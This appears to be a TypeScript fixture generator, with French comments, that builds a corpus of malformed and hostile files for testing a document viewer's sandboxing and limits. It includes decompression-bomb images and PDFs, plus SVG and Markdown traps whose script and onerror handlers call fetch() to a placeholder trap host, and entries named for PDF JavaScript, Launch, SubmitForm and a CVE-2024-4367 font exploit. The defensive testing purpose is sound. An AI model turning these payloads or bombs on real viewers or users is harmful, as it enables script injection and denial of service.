EWyf+FFoKo53ARlxRAAAYSEnzvGEhKCWWfhQQCqOf3+LtgAAGEhJzIBhIS//f/hQQCqOf3+LtgAAGEhJzIBhIS//f/hQQCqOf3+LtgAAGEhJzIBhIS//f/hQQCqOf3+LtgAAGEhJzIBhIS//f/hQQCpR91UrkfPEEAGEendxEfvc2t+Pf62Hbxd1pr//fEJfEo66/3/+8RKOuv9//vESjrr/f/7xEo66/3/+8RKOssA/5Sn+bP93+Jkm+FFSqk53ARs/+FAqqk5/f/9/+FAqqk5/f/9/+FAqqk5/f/9/+FAqqk5/f/9/+FAqqhH3VSuR9H+tXG/PGCGov/98QjtGwAAMJCUKDgGEhKGkQxU+wv9//ujDoAADCQk+k4wkJf9/FT7C/3/+6MOgAAMJCT6TjCQl/38VPsL/f/7ow6AAAwkJPpOMJCX/fxU+wv9//ujDoAADCQk+k4wkJf9/FT66wD/lKf5s/TRIAwj08hJj93fEJ7/4mRF2D/hQRYP4dS9u6p5frYeA3xLQN4yH/yRn+Jkmz/hQL/h1ROTNrVyBTRWB/0WMXP6qfWXyIRETH+cKj/OF1/4BKr/wCX8Ah/AHX+AQv8Ad/AIfwB6/4BBX/AHfwCH8Adf4BC/wB38Ah/AH6v9aDKv+0GAAHIkkSSSROP5wv/AK/gE/4BP8An/wCf4BP+AT/AJ/4BP8An/AJvtBjrj+cJ/8Ar+AP/wB/0Af/3AH/gD/eAP/AD//AD/wB/9AHvtBgAAAAciEREP/NBX/NBDr/zQRV/2goAAA+JkRf3/4UC5Rv60cAL//eNUshw7IK/9/7MzyH61yAb/Zs/9/FBs8/30sl61yAb/Zs/9/FBs8/30sl61yAb/Zs/9/FBs8/30sl61yAb/Zs/9/FBs8/30sl61yAb/Zs/9/FBs8/30sl61yAb/Zs/9/FBs8/30sl61yAb/Zs/9/FBs8/30sl62Ha2HuMxTowWA88fiZEX9/+FFoKo53ARlxQ/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQCqOf3//f/hQQvgTNa1ccDsYIai//3xCO0a/FT7C/3/+8RU+wv9//vEVPsL/f/7xFT7C/3/+8RU+wv9//vEVPsL/f/7xFT7C/3/+8RU+wv9//vEVPsL/f/7xFT7C/3/+8RTowWPLdPiZEVl/+FAwCa1cgL8S0DeRf//Z';

/** Un livre numérisé de six pages, chacune son image JPEG 2000 : il doit rester lisible. */
export function jpeg2000BookPdf(): Buffer {
  const data = Buffer.from(BOOK_PAGE, 'base64');
  const page = (): Placed[] => [
    {
      name: 'Im',
      object: {
        dict: '/Type /XObject /Subtype /Image /Width 2480 /Height 3508 /Filter /JPXDecode',
        data,
      },
      at: [595, 842, 0, 0],
    },
  ];
  return imagePdf(Array.from({ length: 6 }, page));
}

/** Une région JBIG2 de 12 000 × 12 000 (144 Mpx) annoncée 64 × 64 par le dictionnaire. */
export function lyingJbig2Pdf(): Buffer {
  // En-tête de segment (T.88, 7.2) : numéro, type, aucun renvoi, page 1, longueur.
  const segment = (number: number, type: number, data: Buffer) => {
    const header = Buffer.alloc(11);
    header.writeUInt32BE(number, 0);
    header.writeUInt8(type, 4);
    header.writeUInt8(1, 6);
    header.writeUInt32BE(data.length, 7);
    return Buffer.concat([header, data]);
  };
  const info = (length: number) => {
    const data = Buffer.alloc(length);
    data.writeUInt32BE(12_000, 0);
    data.writeUInt32BE(12_000, 4);
    return data;
  };
  // Région générique immédiate, codage arithmétique, pixels adaptatifs par défaut.
  const region = Buffer.concat([
    info(17),
    Buffer.from([0, 3, 0xff, 0xfd, 0xff, 2, 0xfe, 0xfe, 0xfe]),
    Buffer.alloc(64),
    Buffer.from([0xff, 0xac]),
  ]);
  const data = Buffer.concat([
    segment(0, 48, info(19)),
    segment(1, 38, region),
    segment(2, 49, Buffer.alloc(0)),
  ]);
  return imagePdf([
    [
      {
        name: 'Im',
        object: {
          dict: '/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /JBIG2Decode',
          data,
        },
        at: [400, 400, 100, 200],
      },
    ],
  ]);
}

/** Page A4 numérisée à 600 ppp, noir et blanc : un pavé noir au milieu d'une page blanche. */
export function scanA4Pdf(): Buffer {
  const [width, height] = [4960, 7016];
  const stride = width / 8;
  const rows = Buffer.alloc(stride * height, 0xff);
  for (let y = 3000; y < 4000; y += 1) rows.fill(0, y * stride + 200, y * stride + 420);
  return pdfDocument(
    [3],
    [
      pageDict(4, 5).replace('/Resources << ', '/Resources << /XObject << /Im 6 0 R >> '),
      { dict: '', data: latin1('q 595 0 0 842 0 0 cm /Im Do Q') },
      HELVETICA,
      {
        dict:
          `/Type /XObject /Subtype /Image /Width ${String(width)} /Height ${String(height)} ` +
          '/ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /FlateDecode',
        data: deflateSync(rows),
      },
    ],
  );
}

/** AVIF (64 × 64, rouge sur bleu) : une trame AV1 encodée une fois par Chromium (WebCodecs), mise en boîtes. */
export function avifImage(): Buffer {
  return Buffer.from(
    'AAAAHGZ0eXBhdmlmAAAAAGF2aWZtaWYxbWlhZgAAANJtZXRhAAAAAAAAACFoZGxyAAAAAAAAAABwaWN0AAAAAAAAAAAAAAAAAAAAAA5waXRtAAAAAAABAAAAHmlsb2MAAAAARAAAAQABAAAAAQAAAPYAAAA5AAAAI2lpbmYAAAAAAAEAAAAVaW5mZQIAAAAAAQAAYXYwMQAAAABWaXBycAAAADhpcGNvAAAAFGlzcGUAAAAAAAAAQAAAAEAAAAAQcGl4aQAAAAADCAgIAAAADGF2MUOBAAwAAAAAFmlwbWEAAAAAAAAAAQABAwECgwAAAEFtZGF0EgAKDAAAAAKv/4A0QENAYTInEEoACCCCEAAgtFrMmQDqNrwnKHCS3wrrAfQRBjVgv8TA1Bs2vaD0',
    'base64',
  );
}

// --- SVG ---

/** Script, `foreignObject` et image distante : jamais affiché, ni sous son nom ni renommé `.png`. */
export function svgImage(): Buffer {
  return Buffer.from(
    `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200" onload="console.log('${MARKER} svg-onload')">
  <script>console.log('${MARKER} svg-script'); fetch('${TRAP_HOST}/svg-script')</script>
  <image href="${TRAP_HOST}/pixel.png" width="10" height="10"/>
  <foreignObject width="100" height="100">
    <iframe xmlns="http://www.w3.org/1999/xhtml" src="${TRAP_HOST}/foreign"></iframe>
  </foreignObject>
</svg>
`,
  );
}

// --- JPEG avec orientation EXIF ---

/**
 * Niveaux de gris des quatre quarts, tels qu'ils sont **enregistrés** : haut gauche, haut droit, bas gauche, bas
 * droit. Avec l'orientation 6 (quart de tour horaire), l'affichage lit : bas gauche, haut gauche, bas droit,
 * haut droit.
 */
export const EXIF_STORED = { width: 160, height: 96, levels: [30, 90, 160, 220] } as const;
export const EXIF_SHOWN = [160, 30, 220, 90] as const;

/** JPEG de base en niveaux de gris, à blocs unis : table de quantification à 1, coefficient continu seul. */
export function exifJpeg(): Buffer {
  const { width, height, levels } = EXIF_STORED;
  const segment = (marker: number, body: Buffer) => {
    const head = Buffer.from([0xff, marker, 0, 0]);
    head.writeUInt16BE(body.length + 2, 2);
    return Buffer.concat([head, body]);
  };
  // TIFF « II » : un seul champ, Orientation (0x0112) = 6.
  const exif = Buffer.concat([
    latin1('Exif\0\0II*\0'),
    Buffer.from([8, 0, 0, 0, 1, 0, 0x12, 1, 3, 0, 1, 0, 0, 0, 6, 0, 0, 0, 0, 0, 0, 0]),
  ]);
  const bits: number[] = [];
  const put = (value: number, length: number) => {
    for (let i = length - 1; i >= 0; i -= 1) bits.push((value >> i) & 1);
  };
  let previous = 0;
  for (let y = 0; y < height / 8; y += 1) {
    for (let x = 0; x < width / 8; x += 1) {
      const level = levels[(y < height / 16 ? 0 : 2) + (x < width / 16 ? 0 : 1)] ?? 0;
      const dc = 8 * (level - 128);
      const diff = dc - previous;
      previous = dc;
      const size = diff === 0 ? 0 : Math.abs(diff).toString(2).length;
      put(size, 4); // douze catégories, toutes sur 4 bits
      if (size > 0) put(diff > 0 ? diff : diff + (1 << size) - 1, size);
      put(0, 1); // fin de bloc
    }
  }
  while (bits.length % 8 !== 0) bits.push(1);
  const scan: number[] = [];
  for (let i = 0; i < bits.length; i += 8) {
    const byte = bits.slice(i, i + 8).reduce((a, b) => a * 2 + b, 0);
    scan.push(byte);
    if (byte === 0xff) scan.push(0);
  }
  const table = (kind: number, lengths: number[], symbols: number[]) =>
    Buffer.from([kind, ...Array.from({ length: 16 }, (_, i) => lengths[i] ?? 0), ...symbols]);
  return Buffer.concat([
    Buffer.from([0xff, 0xd8]),
    segment(0xe1, exif),
    segment(0xdb, Buffer.from([0, ...new Array<number>(64).fill(1)])),
    segment(0xc0, Buffer.from([8, 0, height, 0, width, 1, 1, 0x11, 0])),
    segment(0xc4, table(0x00, [0, 0, 0, 12], [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11])),
    segment(0xc4, table(0x10, [1], [0])),
    segment(0xda, Buffer.from([1, 1, 0x00, 0, 63, 0])),
    Buffer.from(scan),
    Buffer.from([0xff, 0xd9]),
  ]);
}

// --- GIF animé ---

/** Deux images de 40 × 40, rouge puis bleue, une demi-seconde chacune, en boucle. */
export function animatedGif(): Buffer {
  const side = 40;
  const le16 = (n: number) => [n & 255, n >> 8];
  const frame = (color: number) => {
    // LZW sans compression : un code d'effacement toutes les deux valeurs garde des codes de 3 bits.
    const codes: number[] = [];
    for (let i = 0; i < side * side; i += 2) codes.push(4, color, color);
    codes.push(5);
    const bytes: number[] = [];
    let buffer = 0;
    let filled = 0;
    for (const code of codes) {
      buffer |= code << filled;
      filled += 3;
      while (filled >= 8) {
        bytes.push(buffer & 255);
        buffer >>= 8;
        filled -= 8;
      }
    }
    if (filled > 0) bytes.push(buffer & 255);
    const blocks: number[] = [];
    for (let i = 0; i < bytes.length; i += 255) {
      const block = bytes.slice(i, i + 255);
      blocks.push(block.length, ...block);
    }
    return Buffer.from([
      0x21,
      0xf9,
      4,
      0,
      ...le16(50),
      0,
      0,
      0x2c,
      0,
      0,
      0,
      0,
      ...le16(side),
      ...le16(side),
      0,
      2,
      ...blocks,
      0,
    ]);
  };
  return Buffer.concat([
    latin1('GIF89a'),
    // Palette globale de 4 couleurs : rouge, bleu, noir, blanc.
    Buffer.from([...le16(side), ...le16(side), 0x81, 0, 0]),
    Buffer.from([255, 0, 0, 0, 0, 255, 0, 0, 0, 255, 255, 255]),
    Buffer.from([0x21, 0xff, 11]),
    latin1('NETSCAPE2.0'),
    Buffer.from([3, 1, 0, 0, 0]),
    frame(0),
    frame(1),
    Buffer.from([0x3b]),
  ]);
}

// --- PNG ---

function png(width: number, height: number, depth: number, color: number, rows: Buffer): Buffer {
  const chunk = (type: string, data: Buffer) => {
    const length = Buffer.alloc(4);
    length.writeUInt32BE(data.length);
    const body = Buffer.concat([latin1(type), data]);
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(body));
    return Buffer.concat([length, body, crc]);
  };
  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header.set([depth, color, 0, 0, 0], 8);
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk('IHDR', header),
    chunk('IDAT', deflateSync(rows, { level: 9 })),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}

/**
 * PNG d'un bit par pixel, tout noir : 20 000 × 20 000 tient en quelques dizaines de Kio et vaut 400 mégapixels
 * une fois décodé. Attention : au réglage actuel, ce fichier fait tuer `clamd` faute de mémoire (tâche 17).
 */
export function giantPng(side = 20_000): Buffer {
  return png(side, side, 1, 0, Buffer.alloc((1 + Math.ceil(side / 8)) * side));
}

/** Image grise plus grande qu'un écran : « Taille réelle » a alors un sens. */
export function largeImage(width = 1600, height = 2400): Buffer {
  const rows = Buffer.alloc((1 + width) * height, 0x80);
  for (let y = 0; y < height; y += 1) rows[y * (1 + width)] = 0;
  return png(width, height, 8, 0, rows);
}

// --- Écriture sur disque ---

/** Une image dont les données ne sont pas un JPEG : pdf.js échoue à la décoder. */
export function damagedImagePdf(): Buffer {
  const image: PdfObject = {
    dict: '/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /DCTDecode',
    data: Buffer.concat([Buffer.from([0xff, 0xd8]), noise(400, 'image-abimee')]),
  };
  return imagePdf([[{ name: 'Im', object: image, at: [400, 400, 100, 200] }]]);
}

/** Un segment JBIG2 de longueur inconnue (T.88, 7.2.7) : le contrôle au décodeur ne sait pas le parcourir. */
export function unknownLengthJbig2Pdf(): Buffer {
  const segment = Buffer.concat([
    // Numéro 0, région générique immédiate, aucun renvoi, page 1, longueur inconnue.
    Buffer.from([0, 0, 0, 0, 38, 0, 1, 0xff, 0xff, 0xff, 0xff]),
    Buffer.alloc(40),
  ]);
  const image: PdfObject = {
    dict: '/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /JBIG2Decode',
    data: segment,
  };
  return imagePdf([[{ name: 'Im', object: image, at: [400, 400, 100, 200] }]]);
}

/**
 * Une image de 64 × 64 sous un masque Flate de 20 000 × 20 000 (400 Mpx) en quelques centaines de Kio. Limite
 * connue (AV87) : pdf.js ne compare jamais un masque à `maxImageSize`.
 */
export function hugeFlateMaskPdf(): Buffer {
  const mask: PdfObject = {
    dict: '/Type /XObject /Subtype /Image /Width 20000 /Height 20000 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /FlateDecode',
    data: deflateSync(Buffer.alloc(20_000 * 20_000, 255)),
  };
  // Le masque est le premier objet libre : 3.
  const image: PdfObject = {
    dict: '/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceRGB /BitsPerComponent 8 /SMask 3 0 R /Filter /FlateDecode',
    data: deflateSync(Buffer.alloc(64 * 64 * 3)),
  };
  return imagePdf([[{ name: 'Im', object: image, at: [400, 400, 100, 200] }]], [mask]);
}

/** Une note qui tente tout ce que le Markdown laisse passer, au milieu d'un contenu ordinaire. */
export function trapMarkdown(): Buffer {
  return Buffer.from(
    `---
titre: Une note piégée
---

# Note d'essai

Un **texte** avec un [lien web](${LINKS.web}), un [script](javascript:console.log('${MARKER}')) et ${TRAP_HOST}/auto.

![une image distante](${TRAP_HOST}/pixel.png)
<img src="${TRAP_HOST}/html.png" onerror="console.log('${MARKER} md-onerror')">
<script>console.log('${MARKER} md-script'); fetch('${TRAP_HOST}/md-script')</script>
<iframe src="${TRAP_HOST}/frame"></iframe>

- [x] fait
- [ ] à faire

| Colonne | Une autre colonne assez longue | Une troisième colonne, plus longue encore |
|---|---|---|
| a | b | c |

\`\`\`sh
une ligne de code trop longue pour un téléphone, qui doit défiler seule sans élargir la page autour d'elle
\`\`\`

## Fin
`,
  );
}

export const CORPUS: Readonly<Record<string, () => Buffer>> = {
  'jpeg2000-demesure.pdf': jpeg2000BombPdf,
  'jpeg2000-dictionnaire-menteur.pdf': lyingJpeg2000Pdf,
  'jpeg2000-masque.pdf': maskJpeg2000Pdf,
  'jpeg2000-quatre-images.pdf': fourJpeg2000Pdf,
  'livre-jpeg2000-300ppp.pdf': jpeg2000BookPdf,
  'jbig2-region-menteuse.pdf': lyingJbig2Pdf,
  'jbig2-longueur-inconnue.pdf': unknownLengthJbig2Pdf,
  'image-abimee.pdf': damagedImagePdf,
  'masque-flate-demesure.pdf': hugeFlateMaskPdf,
  'numerisation-a4-600ppp.pdf': scanA4Pdf,
  'piege-goto.pdf': gotoPdf,
  'douze-pages.pdf': twelvePagesPdf,
  'gros-50-mio.pdf': largePdf,
  'protege.pdf': protectedPdf,
  'piege-javascript.pdf': javaScriptPdf,
  'piege-launch.pdf': launchPdf,
  'piege-uri.pdf': uriPdf,
  'piege-submitform.pdf': submitFormPdf,
  'piege-fichier-incorpore.pdf': attachmentPdf,
  'piege-police-cve-2024-4367.pdf': fontMatrixPdf,
  'jpeg2000.pdf': jpeg2000Pdf,
  'image.jp2': jpeg2000Image,
  'image.avif': avifImage,
  'piege.svg': svgImage,
  'piege.md': trapMarkdown,
  'piege-svg-renomme.png': svgImage,
  'orientation-exif-6.jpg': exifJpeg,
  'anime.gif': animatedGif,
  'geant-20000.png': () => giantPng(),
  'geant-10100.png': () => giantPng(10_100),
  'grande.png': () => largeImage(),
};

if (import.meta.url === pathToFileURL(process.argv[1] ?? '').href) {
  const out = process.argv[2];
  if (out === undefined) throw new Error('usage : build.ts <dossier>');
  mkdirSync(out, { recursive: true });
  for (const [name, make] of Object.entries(CORPUS)) writeFileSync(join(out, name), make());
  console.log(`${String(Object.keys(CORPUS).length)} fichiers écrits dans ${out}`);
}
